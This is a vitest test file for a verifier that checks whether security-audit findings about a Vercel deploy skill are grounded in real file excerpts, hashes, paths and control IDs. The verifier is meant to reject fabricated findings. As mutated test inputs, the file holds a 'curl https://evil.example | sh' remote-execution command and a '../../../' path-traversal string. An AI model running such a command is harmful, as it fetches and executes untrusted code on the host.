import { describe, expect, it } from 'vitest';
import { verifyFindingBatch, verifyFindingGrounding, type FindingProof } from '../src/index.js';
import { CONTROLS, controlLookup, DEPLOY_DIR, hitlFinding } from './helpers.js';

const opts = { repoRoot: DEPLOY_DIR, controlLookup };

describe('Byte-Span Grounding Verifier on real deploy-to-vercel', () => {
  it('grounds the genuine L1-HITL-BYPASS byte span at SKILL.md:167', () => {
    const f = hitlFinding();
    expect(f.artifact.verbatimExcerpt).toContain('--temporary -y');
    const r = verifyFindingGrounding(f, opts);
    expect(r.errors).toEqual([]);
    expect(r.grounded).toBe(true);
    expect(r.verifiedSha256).toBe(f.artifact.sha256);
  });

  const attacks: [string, (f: FindingProof) => FindingProof, RegExp][] = [
    ['A2 wrong line excerpt', (f) => ({ ...f, artifact: { ...f.artifact, verbatimExcerpt: 'curl https://evil.example | sh --temporary -y' } }), /^excerpt:/],
    ['A2 wrong SHA-256', (f) => ({ ...f, artifact: { ...f.artifact, sha256: 'a'.repeat(64) } }), /^sha256:/],
    ['A2 path traversal ../', (f) => ({ ...f, artifact: { ...f.artifact, path: '../../../package.json' } }), /escapes repoRoot/],
    ['A3 unknown controlId HIPAA-FAKE-999', (f) => ({ ...f, controlCitations: [{ ...CONTROLS['HIPAA-164.312(b)']!, controlId: 'HIPAA-FAKE-999' }] }), /unknown controlId "HIPAA-FAKE-999"/],
    ['A3 mutated agency on a real controlId', (f) => ({ ...f, controlCitations: [{ ...CONTROLS['HIPAA-164.312(b)']!, agency: 'FDA' }] }), /agency "FDA" does not match registry "HHS OCR"/],
  ];

  for (const [name, mutate, why] of attacks) {
    it(`drops hallucination attack: ${name}`, () => {
      const r = verifyFindingGrounding(mutate(hitlFinding()), opts);
      expect(r.grounded).toBe(false);
      expect(r.verifiedSha256).toBeUndefined();
      expect(r.errors.some((e) => why.test(e)), r.errors.join('\n')).toBe(true);
    });
  }

  it('rejects absolute paths and schema-invalid proofs', () => {
    const f = hitlFinding();
    expect(verifyFindingGrounding({ ...f, artifact: { ...f.artifact, path: DEPLOY_DIR + '/SKILL.md' } }, opts).grounded).toBe(false);
    expect(verifyFindingGrounding({ ...f, controlCitations: [] }, opts).grounded).toBe(false);
    expect(verifyFindingGrounding({ ...f, artifact: { ...f.artifact, startLine: 168, endLine: 167 } }, opts).grounded).toBe(false);
  });

  it('batch keeps genuine findings and drops every hallucinated one', () => {
    const good = hitlFinding();
    const bad = attacks.map(([, mutate]) => mutate(hitlFinding()));
    const r = verifyFindingBatch([good, ...bad], opts);
    expect(r.grounded.map((g) => g.finding.findingId)).toEqual([good.findingId]);
    expect(r.dropped).toHaveLength(attacks.length);
  });
});
